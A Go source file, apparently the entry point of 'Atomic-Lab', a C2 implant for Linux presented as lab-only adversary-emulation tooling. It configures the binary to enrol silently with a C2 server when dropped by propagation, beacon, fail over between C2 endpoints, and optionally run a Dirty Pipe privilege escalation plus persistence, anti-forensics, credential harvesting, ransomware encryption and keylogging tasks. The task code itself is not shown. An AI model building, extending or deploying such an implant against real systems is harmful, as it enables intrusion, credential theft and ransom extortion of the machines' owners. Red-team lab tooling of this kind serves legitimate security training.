// Command agent is the Atomic-Lab Linux agent. It registers with the C2 over
// TLS using an enrollment token, sends heartbeats, executes tasks and
// reconnects with exponential backoff. For isolated lab use only.
package main

import (
	"context"
	"flag"
	"log/slog"
	"os"
	"os/signal"
	"runtime"
	"strings"
	"syscall"

	"atomic-lab/internal/agent"
)

// Build-time bootstrap defaults. They can be injected with:
//
//	go build -ldflags "-X main.defaultC2=192.168.56.10:1995 -X main.defaultEnrollID=enr_... -X main.defaultEnrollToken=... -X main.defaultPin=<spki_pin_hex>" ./cmd/agent
//
// so a binary delivered as a bare `nohup <path>` (propagation artifact
// delivery) can register with the C2 without command-line arguments or env.
var (
	defaultC2               string
	defaultEnrollID         string
	defaultEnrollToken      string
	defaultPin              string
	defaultRendezvousFile   string
	defaultRendezvousPubKey string
)

func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

func envBool(key string) bool {
	v := os.Getenv(key)
	return v == "1" || v == "true" || v == "TRUE" || v == "yes" || v == "YES"
}

func main() {
	c2 := flag.String("c2", envOr("ATOMIC_C2", defaultC2), "C2 agent gateway address host:port (env ATOMIC_C2; build-time defaultC2)")
	enrollID := flag.String("enroll-id", envOr("ATOMIC_ENROLL_ID", defaultEnrollID), "enrollment id enr_... (env ATOMIC_ENROLL_ID; build-time defaultEnrollID)")
	enrollToken := flag.String("enroll-token", envOr("ATOMIC_ENROLL_TOKEN", defaultEnrollToken), "enrollment token secret (env ATOMIC_ENROLL_TOKEN; build-time defaultEnrollToken)")
	pin := flag.String("pin", envOr("ATOMIC_SERVER_PIN", defaultPin), "hex SHA-256 SPKI pin of the C2 TLS certificate (env ATOMIC_SERVER_PIN; build-time defaultPin)")
	agentID := flag.String("agent-id", envOr("ATOMIC_AGENT_ID", ""), "agent id (default random)")
	rendezvousFile := flag.String("rendezvous-file", envOr("ATOMIC_RENDEZVOUS_FILE", defaultRendezvousFile), "path to ed25519-signed C2 endpoint bundle (env ATOMIC_RENDEZVOUS_FILE; enables multi-endpoint failover)")
	rendezvousPub := flag.String("rendezvous-pubkey", envOr("ATOMIC_RENDEZVOUS_PUBKEY", defaultRendezvousPubKey), "hex ed25519 public key verifying the rendezvous bundle (env ATOMIC_RENDEZVOUS_PUBKEY)")
	heartbeat := flag.Duration("heartbeat", 0, "heartbeat interval override (0 = server value)")
	version := flag.String("version", agent.Version, "agent version string")
	logLevel := flag.String("log-level", "info", "debug|info|warn|error")
	enablePrivescRun := flag.Bool("enable-privesc-run", envBool("ATOMIC_ENABLE_PRIVESC_RUN"), "lab-only: enable local_privesc_run (built-in Dirty Pipe harness and external PrivescHarnessDir harnesses); default false")
	privescHarnessDir := flag.String("privesc-harness-dir", envOr("ATOMIC_PRIVESC_HARNESS_DIR", ""), "directory of operator-supplied lab harnesses named <CVE> (env ATOMIC_PRIVESC_HARNESS_DIR)")
	updatePub := flag.String("update-pub", envOr("ATOMIC_UPDATE_PUB", ""), "hex Ed25519 public key for signed update/artifact verification (env ATOMIC_UPDATE_PUB)")
	updateStagingDir := flag.String("update-staging-dir", envOr("ATOMIC_UPDATE_STAGING_DIR", ""), "staging directory for verified update files (env ATOMIC_UPDATE_STAGING_DIR)")
	enablePostExploit := flag.Bool("enable-post-exploit", envBool("ATOMIC_ENABLE_POST_EXPLOIT"), "lab-only: enable post-exploitation tasks: persistence, evasion/anti-forensics, credential harvesting, ransomware simulation, keylogger and stress vectors (env ATOMIC_ENABLE_POST_EXPLOIT=1); default false")
	ransomKeyDir := flag.String("ransom-key-dir", envOr("ATOMIC_RANSOM_KEY_DIR", ""), "directory where ransom_encrypt stores generated RSA private keys for recovery (env ATOMIC_RANSOM_KEY_DIR)")
	postExploitRoots := flag.String("post-exploit-roots", envOr("ATOMIC_POST_EXPLOIT_ROOTS", ""), "comma-separated root directories destructive post-exploit tasks may touch (env ATOMIC_POST_EXPLOIT_ROOTS); default: OS temp directory")
	flag.Parse()

	level := slog.LevelInfo
	switch *logLevel {
	case "debug":
		level = slog.LevelDebug
	case "warn":
		level = slog.LevelWarn
	case "error":
		level = slog.LevelError
	}
	logger := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: level})).With("component", "agent")
	a, err := agent.New(agent.Config{
		C2Addr: *c2, EnrollID: *enrollID, EnrollToken: *enrollToken, ServerPinSHA256: *pin,
		RendezvousFile: *rendezvousFile, RendezvousPublicKeyHex: *rendezvousPub,
		AgentID: *agentID, Arch: runtime.GOARCH, OS: runtime.GOOS, Version: *version,
		HeartbeatInterval: *heartbeat, Logger: logger,
		EnablePrivescRun: *enablePrivescRun, PrivescHarnessDir: *privescHarnessDir,
		UpdatePublicKeyHex: *updatePub, UpdateStagingDir: *updateStagingDir,
		EnablePostExploit: *enablePostExploit, RansomKeyDir: *ransomKeyDir,
		PostExploitRoots: splitCSV(*postExploitRoots),
	})
	if err != nil {
		logger.Error("invalid agent config", "err", err)
		os.Exit(2)
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	logger.Info("agent starting", "c2", *c2, "rendezvous_file", *rendezvousFile, "arch", runtime.GOARCH, "version", *version, "heartbeat_override", heartbeat.String(), "post_exploit", *enablePostExploit)
	if err := a.Run(ctx); err != nil {
		logger.Error("agent exited with error", "err", err)
		os.Exit(1)
	}
	logger.Info("agent stopped")
}
